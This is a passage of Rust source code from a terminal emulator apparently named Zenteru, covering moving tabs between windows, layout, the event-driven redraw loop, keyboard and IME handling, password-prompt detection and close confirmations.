            Some(t) if self.win_index(t).is_none() => return,
            Some(t) => t.to_string(),
            None => {
                if self.windows[wi].tabs.len() == 1 {
                    return;
                }
                let wid = self.id('w');
                let handle = crate::view::create_window(&wid, origin, self.renderer.device(), self.windows.len(), self.glass);
                let shade = self.new_shade();
                self.windows.push(Win {
                    id: wid.clone(),
                    handle,
                    tabs: Vec::new(),
                    active: 0,
                    panel: None,
                    focus: Focus::Terminal,
                    palette: None,
                    drag: None,
                    hover_tab: None,
                    layout: Layout::default(),
                    hits: Hits::default(),
                    dirty: true,
                    unseen: 0,
                    next_frame: Instant::now(),
                    drawn: Instant::now(),
                    spare: false,
                    panel_drag: false,
                    panel_resize: None,
                    edge_hover: false,
                    shade,
                });
                wid
            }
        };
        let Some(wi) = self.windows.iter().position(|w| w.id == from_id) else { return };
        let tab = self.windows[wi].tabs.remove(ti);
        let sid = tab.session().map(String::from).unwrap_or_default();
        if self.windows[wi].tabs.is_empty() {
            let w = self.windows.remove(wi);
            self.close_guard.forget_window(&w.id);
            w.handle.close();
        } else {
            let w = &mut self.windows[wi];
            w.active = w.active.min(w.tabs.len() - 1);
            w.dirty = true;
        }
        let Some(ti2) = self.win_index(&target) else { return };
        let w = &mut self.windows[ti2];
        let idx = index.min(w.tabs.len());
        w.tabs.insert(idx, tab);
        w.active = idx;
        w.dirty = true;
        w.handle.show();
        if let Some(s) = self.sessions.get_mut(&sid) {
            s.window_id = target.clone();
        }
        self.notices.moved_tab(tid, &target);
        self.relayout(&target);
        // `relayout` resizes sessions only when the window's own grid
        // changes; a tab arriving from a window of another size has to be
        // fitted to this one (it stayed at its old size until the next
        // window resize).
        let l = &self.windows[ti2].layout;
        if let Some(s) = self.sessions.get(&sid).filter(|_| l.cols > 0 && l.rows > 0) {
            s.s.resize(l.cols as u16, l.rows as u16, (l.cell_w as u16, l.cell_h as u16));
        }
        self.emit("layout", None, Json::obj());
    }

    /// Recompute the layout from the view size and resize every session.
    pub fn relayout(&mut self, wid: &str) {
        let Some(wi) = self.win_index(wid) else { return };
        let (wpt, hpt, scale) = self.windows[wi].handle.size();
        let panel_visible = self.windows[wi].panel.as_ref().and_then(|p| self.panels.get(p)).is_some_and(|p| p.visible);
        let fonts = self.renderer.fonts(scale);
        let (cw, ch) = (fonts.cell_w, fonts.cell_h);
        let s = scale as f32;
        let w = wpt as f32 * s;
        let h = hpt as f32 * s;
        let tabbar_h = (TAB_BAR_PT as f32 * s).round();
        let pad = (PAD_PT as f32 * s).round();
        let panel_w = if panel_visible { (self.panel_width_pt as f32 * s).clamp(PANEL_MIN_PT as f32 * s, (w * 0.75).max(PANEL_MIN_PT as f32 * s)).round() } else { 0.0 };
        let cols = (((w - panel_w - 2.0 * pad) / cw).floor() as usize).max(10);
        let status_h = (STATUS_BAR_PT as f32 * s).round();
        let rows = (((h - tabbar_h - status_h - 2.0 * pad) / ch).floor() as usize).max(3);
        let layout = Layout {
            scale,
            w,
            h,
            tabbar_h,
            status_h,
            term_x: pad,
            term_y: tabbar_h + pad,
            cols,
            rows,
            cell_w: cw,
            cell_h: ch,
            panel_x: w - panel_w,
            panel_w,
        };
        let win = &mut self.windows[wi];
        win.handle.set_drawable_size(w, h, scale);
        let changed = win.layout.cols != cols || win.layout.rows != rows || win.layout.scale != scale;
        win.layout = layout;
        win.dirty = true;
        if changed {
            let sids: Vec<String> = win.tabs.iter().filter_map(|t| t.session().map(String::from)).collect();
            for sid in sids {
                if let Some(s) = self.sessions.get(&sid) {
                    s.s.resize(cols as u16, rows as u16, (cw as u16, ch as u16));
                }
            }
        }
    }

    pub fn set_font_size(&mut self, pt: f64) {
        self.renderer.set_font_size(pt.clamp(crate::settings::FONT_MIN, crate::settings::FONT_MAX));
        let ids: Vec<String> = self.windows.iter().map(|w| w.id.clone()).collect();
        for id in ids {
            if let Some(w) = self.win(&id) {
                w.layout.cols = 0;
            }
            self.relayout(&id);
        }
    }

    /// Draw a window again from scratch: fresh fonts and glyphs, a fresh
    /// layout and drawable, and every row repainted, now. The terminal
    /// contents and the programs in it are left as they are.
    pub fn rerender(&mut self, wid: &str) {
        self.renderer.reset();
        // The atlas is shared: every window's glyphs must be redrawn.
        self.windows.iter_mut().for_each(|w| w.dirty = true);
        self.relayout(wid);
        let sids: Vec<String> = self.win(wid).map(|w| w.tabs.iter().filter_map(|t| t.session().map(String::from)).collect()).unwrap_or_default();
        for sid in sids {
            self.mark_session_dirty(&sid);
        }
        crate::ui::draw(self, wid);
    }

    // ---- the main loop ------------------------------------------------

    // Nothing here runs unless there is a reason to (see "The main loop"
    // in view.rs). Whatever changes the picture must be one of:
    // - a dirty window (`Win::dirty`), set by whatever changed it on the
    //   main thread: keys, the mouse, the IME, focus, resizing, commands,
    //   settings, panels, API handlers;
    // - a dirty session (`Session::dirty`): the reader thread wakes the
    //   loop when it sets it, the main thread sets it for its own changes
    //   (scrolling, the selection);
    // - a request or a finished job (`service`, woken by their threads);
    // - time: `next_deadline` names the next of the clock's minute, a
    //   step of the glass on its way to another tint, a confirmation, a call's timeout, a new tab's first line, a bell
    //   wearing off, held-back screen_update events and the `SETTLE` ticks;
    // - a frame that asks for another (the bell's flash) leaves its window
    //   dirty.
    // `due` turns these into when to run `tick`.

    pub fn tick(&mut self) {
        let started = Instant::now();
        self.ticked = started;
        self.tick_inner(started);
        self.renderer.stats.ticks += 1;
        self.renderer.stats.tick_ns += started.elapsed().as_nanos() as u64;
    }

    /// What doesn't wait for a tick: API requests are answered as they
    /// arrive, and a finished background job says how it went.
    pub fn service(&mut self) {
        self.poll_api();
        while let Ok(j) = self.jobs_rx.try_recv() {
            match j.result {
                Ok(m) => self.say(&j.window, &m),
                Err(e) => {
                    self.notices.push(&j.window, j.tab.as_deref(), &e, j.retry);
                    if let Some(w) = self.win(&j.window) {
                        w.dirty = true;
                    }
                }
            }
        }
    }

    /// When `tick` has something to do.
    pub fn due(&self, now: Instant) -> Due {
        let mut work: Option<Instant> = None;
        let mut want = |at: Instant| work = Some(work.map_or(at, |w| w.min(at)));
        // A dirty window is drawn when its display can show another frame.
        // One nobody can see waits, dirty, until it shows again.
        // One in the middle of a synchronized update waits for its end (a
        // session's output brings that) or for `SYNC_MAX`.
        let held = |w: &Win| w.active_session().and_then(|sid| self.sessions.get(sid)).and_then(|s| s.sync_since).map(|t| t + SYNC_MAX).filter(|t| *t > now);
        // Its frame waits for nothing else: not for a tick that drew nothing.
        if let Some(at) = self.windows.iter().filter(|w| w.dirty && w.handle.is_visible()).map(|w| held(w).unwrap_or(w.frame_at(now))).min() {
            want(at);
        }
        // What a session printed is looked at when its window can draw it,
        // and during a flood no more often than `TICK_MIN`. Where nobody
        // sees it (a tab that isn't showing, a hidden window) `UNSEEN_POLL`
        // is soon enough: all that is waiting there is a title, a bell, an
        // event for a plugin.
        for (sid, s) in self.sessions.iter().filter(|(_, s)| s.s.dirty.load(Ordering::Acquire)) {
            let shows = self.windows.iter().find(|w| w.id == s.window_id && w.active_session() == Some(sid.as_str()) && w.handle.is_visible());
            want(shows.map_or(self.heard + UNSEEN_POLL, |w| w.frame_at(now).max(self.heard + TICK_MIN)));
        }
        // What is due by the clock keeps `TICK_MIN` from the last tick,
        // whatever else goes wrong.
        let next = self.next_deadline();
        if next <= now || self.quit_requested || (self.windows.is_empty() && self.quit_when_empty()) || !self.pending_alerts.is_empty() {
            want(self.ticked + TICK_MIN);
        }
        work.map_or(Due::Later(next), Due::Work)
    }

    /// Is the window's active tab in the middle of a synchronized update
    /// (mode 2026: the program has said "hold on" and not yet "done")? Then
    /// its frame waits: what is on screen now is half the old picture and
    /// half the new.
    fn mid_update(&mut self, wid: &str, now: Instant) -> bool {
        let sid = self.windows.iter().find(|w| w.id == wid).and_then(|w| w.active_session());
        let Some(s) = sid.and_then(|sid| self.sessions.get_mut(sid)) else { return false };
        if !s.s.term.lock().unwrap().modes.sync_output {
            s.sync_since = None;
            return false;
        }
        now < *s.sync_since.get_or_insert(now) + SYNC_MAX
    }

    /// The next thing that happens by the clock alone.
    fn next_deadline(&self) -> Instant {
        let mut at = self.minute_at;
        let mut by = |t: Instant| at = at.min(t);
        // ZENTERU_HEARTBEAT=1 keeps ticking whatever happens, as the timer
        // this loop replaced did: if something only redraws with it set,
        // a source of change is missing from the list above.
        static HEARTBEAT: std::sync::OnceLock<bool> = std::sync::OnceLock::new();
        if *HEARTBEAT.get_or_init(|| std::env::var_os("ZENTERU_HEARTBEAT").is_some()) {
            by(self.ticked + TICK_MIN);
        }
        self.calls.values().for_each(|c| by(c.deadline));
        self.shell_waiters.iter().for_each(|w| by(w.deadline));
        if let Some(t) = self.notices.next_expiry() {
            by(t);
        }
        for s in self.sessions.values() {
            if let Some(l) = &s.first_line {
                by(l.1);
            }
            if let Some(b) = s.bell {
                by(b + BELL_SHOWN);
            }
            if let Some((_, since)) = &s.new_job {
                by(*since + JOB_SETTLED);
            }
        }
        if !self.screen_emit_due.is_empty() {
            by(self.last_screen_emit + Duration::from_millis(34));
        }
        // The glass shifting, or looking at what is behind it once more.
        self.windows.iter().filter_map(|w| w.shade.next().filter(|_| w.handle.is_visible())).for_each(&mut by);
        if let Some(d) = SETTLE.get(self.settle.1) {
            by(self.settle.0 + *d);
        }
        at
    }

    fn tick_inner(&mut self, now: Instant) {
        self.service();
        self.poll_sessions();
        self.expire_waits();
        self.ask_titles();
        self.answer_closes();
        self.run_first_lines(now);
        // The status bar clock: redraw when the minute turns.
        let (_, minute) = crate::clock::now();
        if minute != self.last_minute || now >= self.minute_at {
            if minute != self.last_minute {
                self.windows.iter_mut().for_each(|w| w.dirty = true);
            }
            self.last_minute = minute;
            // A moment into the next minute, so that it has surely begun.
            let secs = std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).map_or(0.0, |d| d.as_secs_f64());
            self.minute_at = now + Duration::from_secs_f64(60.0 - secs % 60.0 + 0.02);
        }
        self.sync_input_source();
        for w in &mut self.windows {
            if w.shade.next().is_some_and(|t| t <= now) && w.handle.is_visible() {
                let step = w.shade.step(now);
                w.dirty |= step.draw;
                if step.look {
                    w.handle.look_behind();
                }
            }
        }
        let ids: Vec<String> = self.windows.iter().map(|w| w.id.clone()).collect();
        for id in ids {
            let needs = {
                let Some(w) = self.windows.iter().find(|w| w.id == id) else { continue };
                // A window nobody can see is not drawn: it stays dirty, and
                // the first tick after it shows again draws it. Nor is one
                // drawn more often than its display shows frames.
                (w.dirty || w.active_session().and_then(|sid| self.sessions.get(sid)).is_some_and(|s| s.s.dirty.load(Ordering::Acquire))) && w.handle.is_visible() && now >= w.frame_at(now)
            };
            if needs && !self.mid_update(&id, now) {
                crate::ui::draw(self, &id);
            }
        }
        if std::mem::take(&mut self.stirred) {
            self.settle = (now, 0);
        }
        while SETTLE.get(self.settle.1).is_some_and(|d| self.settle.0 + *d <= now) {
            self.settle.1 += 1;
        }
        for wid in self.notices.expire(Instant::now()) {
            if let Some(w) = self.win(&wid) {
                w.dirty = true;
            }
        }
        if !self.pending_alerts.is_empty() {
            let alerts = std::mem::take(&mut self.pending_alerts);
            for (conn, id, title, body, buttons) in alerts {
                let idx = crate::view::run_alert(&title, &body, &buttons);
                if let Some(api) = &self.api {
                    api.reply(conn, &id, Ok(Json::obj().with("index", idx)));
                }
            }
        }
    }

    /// Password mode: echo off + canonical input (or a raw secret prompt).
    /// The tty doesn't say when that changes, so this asks it: at every
    /// tick, and before anything that goes by it (typing, an API request).
    fn sync_password_mode(&mut self, sid: &str) {
        let Some(s) = self.sessions.get_mut(sid) else { return };
        let pw = s.s.password_mode() || s.raw_pw;
        if pw != s.pwd.active {
            if pw {
                use crate::settings_page::{SudoAuth, sudo_auth_state};
                s.pwd.offer_touch_id = s.s.job_name().as_deref() == Some("sudo") && sudo_auth_state() == SudoAuth::None;
            } else {
                s.pwd.wipe();
            }
            s.pwd.active = pw;
            let w = s.window_id.clone();
            if let Some(api) = &self.api {
                api.emit("password_mode", Some(sid), Json::obj().with("session_id", sid).with("active", pw));
            }
            if let Some(win) = self.windows.iter_mut().find(|x| x.id == w) {
                win.dirty = true;
            }
        }
    }

    /// The keys pressed in the window go to a password field.
    fn password_shown(&self, wi: usize) -> bool {
        let w = &self.windows[wi];
        w.palette.is_none() && w.focus == Focus::Terminal && w.active_session().and_then(|sid| self.sessions.get(sid)).is_some_and(|s| s.pwd.active)
    }

    /// A password field takes Latin letters only, as macOS's own do: with
    /// 한글 or かな still on from the line before, nobody could see why the
    /// password is wrong. Afterwards the input source is what it was.
    fn sync_input_source(&mut self) {
        let key = self.windows.iter().position(|w| w.handle.is_key());
        let on = key.filter(|wi| self.password_shown(*wi));
        if on.map(|wi| &self.windows[wi].id) == self.latin.as_ref().map(|l| &l.wid) {
            return;
        }
        // Another app has the keyboard: nothing changes under its hands.
        if key.is_none() && !self.windows.is_empty() {
            return;
        }
        self.end_latin_only();
        let Some(wi) = on else { return };
        let w = &self.windows[wi];
        // What was being composed belongs to no password.
        w.handle.discard_marked_text();
        let before = platform::InputSource::current();
        w.handle.set_latin_only(true);
        let now = platform::input_source_id();
        let wid = w.id.clone();
        if let Some(s) = w.active_session().map(String::from).and_then(|sid| self.sessions.get_mut(&sid)) {
            s.preedit.clear();
        }
        self.latin = Some(LatinOnly { wid, before: before.filter(|b| b.id() != now).map(|b| (b, now)) });
    }

    fn end_latin_only(&mut self) {
        let Some(l) = self.latin.take() else { return };
        if let Some(w) = self.win(&l.wid) {
            w.handle.set_latin_only(false);
        }
        // Back to what it was, unless another was chosen since.
        if let Some((before, _)) = l.before.filter(|b| platform::input_source_id() == b.1) {
            before.select();
        }
    }

    fn poll_sessions(&mut self) {
        let mut exited = Vec::new();
        let sids: Vec<String> = self.sessions.keys().cloned().collect();
        let screen_subs = self.api.as_ref().is_some_and(|a| a.has_subscribers("screen_update"));
        // (window, tab) of the sessions that printed, and the windows to
        // draw again for another reason.
        let mut printed: Vec<(String, String, u64)> = Vec::new();
        let mut redraw: Vec<String> = Vec::new();
        let mut titles_changed = false;
        for sid in sids {
            let Some(s) = self.sessions.get_mut(&sid) else { continue };
            if s.s.exited.load(Ordering::Acquire) {
                exited.push(s.tab_id.clone());
                continue;
            }
            let (events, phase, cmd, status, cwd) = {
                let mut t = s.s.term.lock().unwrap();
                let ev = t.take_events();
                (ev, t.prompt.phase, t.prompt.command.clone(), t.prompt.exit_status, t.prompt.cwd.clone())
            };
            self.sync_password_mode(&sid);
            let Some(s) = self.sessions.get_mut(&sid) else { continue };
            let pw = s.pwd.active;
            // The flag is taken here for every tab, and the window marked
            // for a redraw instead: output that lands between this check and
            // the draw would otherwise be drawn but never checked (the
            // password warnings below would miss the last keystroke).
            let changed = s.s.dirty.swap(false, Ordering::AcqRel);
            if changed {
                printed.push((s.window_id.clone(), s.tab_id.clone(), s.fresh.swap(0, Ordering::AcqRel)));
                (self.stirred, self.heard) = (true, self.ticked);
            }
            // The bell on a tab's title goes away by itself.
            if s.bell.is_some_and(|b| b.elapsed() >= BELL_SHOWN) {
                s.bell = None;
                redraw.push(s.window_id.clone());
            }
            if changed {
                // Warnings depend on what's on screen. The command line is
                // read only to look for a remembered password in it.
                let look = !pw && !self.secrets.is_empty();
                let (line_before_cursor, edit, alt, cursor, editing) = {
                    let t = s.s.term.lock().unwrap();
                    let (line, edit) = screen_texts(&t, look);
                    (line, edit, t.alt_screen(), t.cursor_abs(), t.prompt.phase == PromptPhase::Editing)
                };
                let cur_line = cursor.0;
                let echo = s.s.echo_on();
                if echo || alt || (s.raw_pw && (cur_line != s.raw_pw_line || (editing && s.last_phase != PromptPhase::Editing))) {
                    s.raw_pw = false;
                } else if !s.raw_pw
                    && !editing
                    && s.typed_line != Some(cur_line)
                    && !s.s.is_shell_foreground()
                    && prompt_asks_for_secret(&line_before_cursor)
                {
                    s.raw_pw_line = cur_line;
                    // Echo off, not canonical (else password_mode() caught it):
                    // a TUI prompt asking for a secret. It draws its own
                    // asterisks, so detection happens before typing starts.
                    s.raw_pw = true;
                    s.s.dirty.store(true, Ordering::Release);
                }
                s.echoed = if pw || !echo {
                    None
                } else if s.typed_line != Some(cur_line) {
                    prompt_asks_for_secret(&line_before_cursor).then_some(cursor)
                } else {
                    s.echoed.filter(|from| from.0 == cur_line && from.1 <= cursor.1)
                };
                let matched = look && self.secrets.matches(&edit);
                if !matched {
                    s.confirm_enter = false;
                }
                s.secret_in_line = matched;
                if screen_subs {
                    self.screen_emit_due.push(sid.clone());
                }
            }
            for e in events {
                match e {
                    Event::Title(t) => {
                        // One layout event for the tick, below, and one
                        // redraw of its tab bar: a program can set its title
                        // thousands of times between two ticks, or set the
                        // one it already has.
                        if s.title != t {
                            titles_changed = true;
                            redraw.push(s.window_id.clone());
                        }
                        s.title = t;
                    }
                    Event::Bell => {
                        s.bell = Some(Instant::now());
                        redraw.push(s.window_id.clone());
                    }
                    Event::Clipboard(t) => platform::set_clipboard_text(&t),
                    Event::Cwd(_) => {}
                    Event::Notify(t, b) => {
                        if s.notify_gate.allow(Instant::now()) {
                            platform::notify(&t, &b);
                        }
                    }
                    Event::UserVar(n, v) => {
                        s.vars.insert(format!("user.{n}"), v.clone());
                        if let Some(api) = &self.api {
                            api.emit("variable", Some(&sid), Json::obj().with("session_id", sid.as_str()).with("name", format!("user.{n}")).with("value", v));
                        }
                    }
                    Event::Prompt(p) => {
                        if self.notices.on_prompt(&s.tab_id, p) {
                            redraw.push(s.window_id.clone());
                        }
                        if let Some(api) = &self.api {
                            let state = phase_name(p);
                            api.emit(
                                "prompt",
                                Some(&sid),
                                Json::obj()
                                    .with("session_id", sid.as_str())
                                    .with("state", state)
                                    .with("command", cmd.clone())
                                    .with("exit_status", status.map(|v| v as i64))
                                    .with("cwd", cwd.clone()),
                            );
                        }
                    }
                    // History is what the user entered at this tab's shell
                    // (see `Sess::sending`), not every command line that
                    // some output wrapped in prompt marks.
                    Event::Ran(c) => {
                        s.s.history.push(c);
                        if s.s.history.len() > 200 {
                            s.s.history.remove(0);
                        }
                    }
                    Event::Completions(payload) => {
                        let mut done = Vec::new();
                        for (i, w) in self.shell_waiters.iter().enumerate() {
                            if w.session == sid {
                                done.push(i);
                            }
                        }
                        for i in done.into_iter().rev() {
                            let w = self.shell_waiters.remove(i);
                            let v = Json::parse(&payload).unwrap_or_else(|_| Json::obj().with("candidates", Json::Arr(vec![])));
                            if let Some(api) = &self.api {
                                api.reply(w.conn, &w.req, Ok(v));
                            }
                        }
                    }
                }
            }
            s.last_phase = phase;
        }
        if titles_changed {
            self.emit("layout", None, Json::obj());
        }
        if !self.screen_emit_due.is_empty() && self.last_screen_emit.elapsed() > Duration::from_millis(33) {
            let due = std::mem::take(&mut self.screen_emit_due);
            let mut seen = std::collections::HashSet::new();
            for sid in due {
                if seen.insert(sid.clone()) {
                    self.emit("screen_update", Some(&sid), Json::obj().with("session_id", sid.as_str()));
                }
            }
            self.last_screen_emit = Instant::now();
        }
        // What a tab prints shows only while it is the window's active
        // tab. In any other tab it changes the picture only through what
        // the tab bar says about it: its title (the job running in it,
        // when the program set none), and a question bar's list of jobs.
        let asking = self.close_guard.asking().is_some();
        for w in &mut self.windows {
            let showing = |tid: &str| w.tabs.get(w.active).is_some_and(|t| t.id == tid);
            let retitled = |tid: &str| w.tabs.iter().find(|t| t.id == tid).is_some_and(|t| !w.hits.titles.iter().any(|(id, title)| id == tid && *title == crate::ui::tab_title(t, &self.sessions)));
            if redraw.contains(&w.id) || printed.iter().any(|(wid, tid, _)| *wid == w.id && (asking || showing(tid) || retitled(tid))) {
                w.dirty = true;
            }
            if let Some(at) = printed.iter().filter(|(wid, tid, at)| *wid == w.id && *at != 0 && showing(tid)).map(|p| p.2).min() {
                w.unseen = if w.unseen == 0 { at } else { w.unseen.min(at) };
            }
        }
        for tid in exited {
            self.close_tab(&tid);
        }
    }

    fn expire_waits(&mut self) {
        let now = Instant::now();
        let expired: Vec<String> = self.calls.iter().filter(|(_, c)| c.deadline <= now).map(|(k, _)| k.clone()).collect();
        for id in expired {
            if let Some(api) = &self.api {
                api.forget(&id);
            }
            self.call_done(&id, Ok(Json::Null));
        }
        let mut i = 0;
        while i < self.shell_waiters.len() {
            if self.shell_waiters[i].deadline <= now {
                let w = self.shell_waiters.remove(i);
                if let Some(api) = &self.api {
                    api.reply(w.conn, &w.req, Err(("unsupported", "no shell integration answered".into())));
                }
            } else {
                i += 1;
            }
        }
    }

    // ---- keyboard -----------------------------------------------------

    /// Handle a key press. Returns false when it should go to the IME
    /// (`interpretKeyEvents`) instead.
    pub fn key_down(&mut self, wid: &str, key: Key, mods: Mods, has_marked: bool) -> bool {
        self.chord_input();
        let Some(wi) = self.win_index(wid) else { return true };
        self.windows[wi].dirty = true;
        // Any key answers a question with keep (and is spent on it).
        if self.close_cancel() {
            return true;
        }

        if self.windows[wi].palette.is_some() {
            if has_marked {
                // Composing (한글 / かな) inside the bar: the IME owns the keys.
                return false;
            }
            return self.commands_key(wid, &key, mods);
        }
        if let Some(handler) = self.keybinding_handler(&key, mods) {
            self.invoke_command(wid, &handler);
            return true;
        }
        if self.windows[wi].focus == Focus::Panel {
            return self.panel_key(wid, &key, mods, has_marked);
        }
        if self.windows[wi].on_settings() {
            if has_marked {
                return false;
            }
            return self.settings_key(wid, &key, mods);
        }
        let Some(sid) = self.windows[wi].active_session().map(String::from) else { return true };
        self.sync_password_mode(&sid);
        self.sync_input_source();

        // Completion menu navigation.
        if self.sessions.get(&sid).is_some_and(|s| s.menu.is_some()) && !has_marked {
            if self.menu_key(&sid, &key, mods) {
                return true;
            }
        }

        let (alt_screen, modes) = {
            let Some(s) = self.sessions.get(&sid) else { return true };
            let t = s.s.term.lock().unwrap();
            (t.alt_screen(), t.modes.clone())
        };

        // Password guard on a normal field.
        if let Some(s) = self.sessions.get_mut(&sid) {
            if s.secret_in_line && !s.pwd.active {
                match key {
                    Key::Enter if !s.confirm_enter => {
                        s.confirm_enter = true;
                        return true;
                    }
                    Key::Escape => {
                        self.secret_choice(&sid, false);
                        return true;
                    }
                    _ => {}
                }
            }
        }

        // Function keys go through the input method first (JIS Korean uses
        // F6–F10); doCommandBySelector encodes them if it passes.
        if matches!(key, Key::F(_)) {
            return false;
        }
        if has_marked {
            // Never in a password field (the request carries the line and
            // the preedit: the syllable being composed): the IME keeps Tab.
            let password = self.sessions.get(&sid).is_some_and(|s| s.pwd.active);
            if key == Key::Tab && !password && self.ime_provider_for_current().is_some() {
                self.start_completion(&sid, mods.shift, true);
                return true;
            }
            return false;
        }

        // Natural text editing.
        let action = match (&key, mods.alt, mods.cmd) {
            (Key::Left, true, false) => Some(EditAction::WordLeft),
            (Key::Right, true, false) => Some(EditAction::WordRight),
            (Key::Backspace, true, false) => Some(EditAction::DeleteWordBack),
            (Key::Delete, true, false) => Some(EditAction::DeleteWordForward),
            (Key::Left, false, true) => Some(EditAction::LineStart),
            (Key::Right, false, true) => Some(EditAction::LineEnd),
            (Key::Backspace, false, true) => Some(EditAction::DeleteToLineStart),
            (Key::Delete, false, true) => Some(EditAction::DeleteToLineEnd),
            _ => None,
        };
        if let Some(a) = action {
            let bytes = {
                let s = &self.sessions[&sid];
                let t = s.s.term.lock().unwrap();
                let (line, cur) = t.edit_line();
                input::encode_edit(a, &line, cur, alt_screen)
            };
            self.send_user(&sid, &bytes);
            return true;
        }
        if mods.cmd {
            return match key {
                Key::Up => {
                    self.with_term(&sid, |t| t.jump_to_prompt(-1));
                    true
                }
                Key::Down => {
                    self.with_term(&sid, |t| t.jump_to_prompt(1));
                    true
                }
                _ => true,
            };
        }

        if key == Key::Tab && !mods.ctrl && !alt_screen {
            let shell_editing = self.sessions.get(&sid).is_some_and(|s| !s.pwd.active && s.s.at_prompt());
            if shell_editing && self.completion_provider().is_some() {
                self.start_completion(&sid, mods.shift, false);
                return true;
            }
        }

        let special = !matches!(key, Key::Text(_));
        if special || mods.ctrl {
            let bytes = input::encode_key(&key, mods, &modes);
            self.send_user(&sid, &bytes);
            return true;
        }
        false
    }

    /// Encode a key the IME passed on (doCommandBySelector:) and send it.
    pub fn encode_and_send(&mut self, wid: &str, key: &Key, mods: Mods) {
        let Some(wi) = self.win_index(wid) else { return };
        if self.windows[wi].palette.is_some() || self.windows[wi].focus == Focus::Panel {
            // Re-run through our own handling without the IME.
            self.key_down(wid, key.clone(), mods, false);
            return;
        }
        let Some(sid) = self.windows[wi].active_session().map(String::from) else { return };
        let modes = self.sessions[&sid].s.term.lock().unwrap().modes.clone();
        let bytes = input::encode_key(key, mods, &modes);
        self.send_user(&sid, &bytes);
    }

    pub fn focus_event(&mut self, wid: &str, active: bool) {
        let sid = self.win(wid).and_then(|w| w.active_session()).map(String::from);
        if let Some(sid) = &sid {
            if let Some(s) = self.sessions.get(sid) {
                let fe = s.s.term.lock().unwrap().modes.focus_events;
                if fe {
                    s.s.write(if active { b"\x1b[I" } else { b"\x1b[O" });
                }
            }
        }
        self.emit("focus", sid.as_deref(), Json::obj().with("window_id", wid).with("active", active));
    }

    pub fn splash_info(&mut self, sid: Option<&str>) -> crate::splash::Info {
        let scale = self.windows.first().map(|w| w.layout.scale).filter(|s| *s > 0.0).unwrap_or(2.0);
        let font = self.renderer.fonts(scale).describe();
        let shell = sid.and_then(|s| self.sessions.get(s)).map(|s| s.s.shell.clone()).filter(|s| !s.is_empty());
        let mut plugins: Vec<String> = self.plugins.iter().map(|(n, _)| n.clone()).collect();
        plugins.sort();
        crate::splash::Info { version: zenteru_text::brand::VERSION.to_string(), shell, font: Some(font), plugins }
    }

    /// A key or click: any chord in progress was a shortcut instead.
    pub fn chord_input(&mut self) {
        self.cmd_chord.other_input();
        self.opt_chord.other_input();
        self.alt_chord.other_input();
    }

    /// Plain ⌘W / ⌘Q pressed in window `wid` (raw modifierFlags).
    pub fn close_key(&mut self, wid: &str, kind: crate::close_guard::Kind, flags: u64, repeat: bool) {
        use crate::close_guard::{Action, Side};
        self.chord_input();
        let tab = self.win(wid).and_then(|w| w.active_tab_id());
        let busy = self.win_index(wid).and_then(|i| self.windows[i].active_session()).and_then(|sid| self.sessions.get(sid)).is_some_and(|s| s.busy());
        let action = self.close_guard.press(kind, Side::of(flags), repeat, tab.as_deref(), busy, self.right_w);
        if std::env::var_os("ZENTERU_DEBUG").is_some() {
            let tabs = self.win(wid).map(|w| w.tabs.len()).unwrap_or(0);
            eprintln!("zenteru: close_key {kind:?} flags={flags:#x} side={:?} repeat={repeat} -> {action:?} (tabs {tabs})", Side::of(flags));
        }
        self.windows.iter_mut().for_each(|w| w.dirty = true);
        match action {
            Action::Close(t) => self.close_tab(&t),
            Action::Quit => self.quit_requested = true,
            Action::Ask | Action::Ignore => {}
        }
    }

    /// Put a question up.
    fn ask(&mut self, q: crate::close_guard::Question) {
        self.close_guard.ask(q);
        self.windows.iter_mut().for_each(|w| w.dirty = true);
    }

    /// A button of the question that is up.
    fn confirm(&mut self, c: Confirm) {
        use crate::close_guard::Question;
        let asked = self.close_guard.take();
        self.windows.iter_mut().for_each(|w| w.dirty = true);
        let Confirm::Go(drawn) = c else { return };
        match asked.filter(|q| drawn.same(q)) {
            Some(Question::Tab(t)) => self.close_tab(&t),
            Some(Question::Tabs { tabs, .. }) => tabs.iter().for_each(|t| self.close_tab(t)),
            Some(Question::Window(w)) => self.close_window(&w),
            Some(Question::Quit) => self.quit_requested = true,
            Some(Question::Script { window, plan, .. }) => self.run_script(&window, plan),
            None => {}
        }
    }

    /// Something other than an idle shell runs in the tab.
    fn tab_busy(&self, tid: &str) -> bool {
        self.find_tab(tid).and_then(|(wi, ti)| self.windows[wi].tabs[ti].session()).and_then(|sid| self.sessions.get(sid)).is_some_and(|s| s.busy())
    }

    /// Close a tab by its ×, a middle click or its menu: at once while only
    /// an idle shell is in it, else the tab asks.
    pub fn close_tab_or_ask(&mut self, tid: &str) {
        if self.tab_busy(tid) {
            self.ask(crate::close_guard::Question::Tab(tid.to_string()));
        } else {
            self.close_tab(tid);
        }
    }

    /// Close a tab for a plugin: with `force` at once, else as its × does.
    /// When the tab asks, the reply waits for the answer (`answer_closes`).
    fn close_for(&mut self, conn: ConnId, id: &Json, tid: &str, force: bool) -> Option<Result<Json, (&'static str, String)>> {
        if force {
            self.close_tab(tid);
        } else {
            self.close_tab_or_ask(tid);
        }
        if self.find_tab(tid).is_some() {
            self.closing.push((conn, id.clone(), tid.to_string()));
            return None;
        }
        Some(Ok(Json::obj().with("closed", true)))
    }

    /// Reply to the plugins whose tab has closed since, or no longer asks.
    fn answer_closes(&mut self) {
        let (waiting, answered): (Vec<_>, Vec<_>) = std::mem::take(&mut self.closing).into_iter().partition(|(_, _, tid)| self.close_guard.tab() == Some(tid) && self.find_tab(tid).is_some());
        self.closing = waiting;
        for (conn, id, tid) in answered {
            let closed = self.find_tab(&tid).is_none();
            if let Some(api) = &self.api {
                api.reply(conn, &id, Ok(Json::obj().with("closed", closed)));
            }
        }
    }

    /// The chosen glass, or solid where the blur behind a window can't be
    /// had.
    pub fn glass_here(&self) -> Glass {
        if crate::view::blur_available() { self.glass } else { Glass::Solid }
    }

    /// A new window's tint: it starts as the window in front has it.
    fn new_shade(&self) -> Shade {
        let shade = Shade::new(self.glass_here(), zenteru_text::palette::current().light, Instant::now());
        match self.windows.iter().find(|w| w.handle.is_key()).or(self.windows.last()) {
            Some(w) => shade.starting_from(&w.shade),
            None => shade,
        }
    }

    /// The window server's word on how bright it is behind a piece of a
    /// window (glass.rs).
    pub fn backdrop_told(&mut self, wid: &str, piece: usize, brightness: f32) {
        if let Some(w) = self.win(wid) {
            w.shade.told(piece, brightness, Instant::now());
        }
    }

    /// A window moved, or came back into view.
    pub fn backdrop_stirred(&mut self, wid: &str) {
        if let Some(w) = self.win(wid) {
            w.shade.stir(Instant::now());
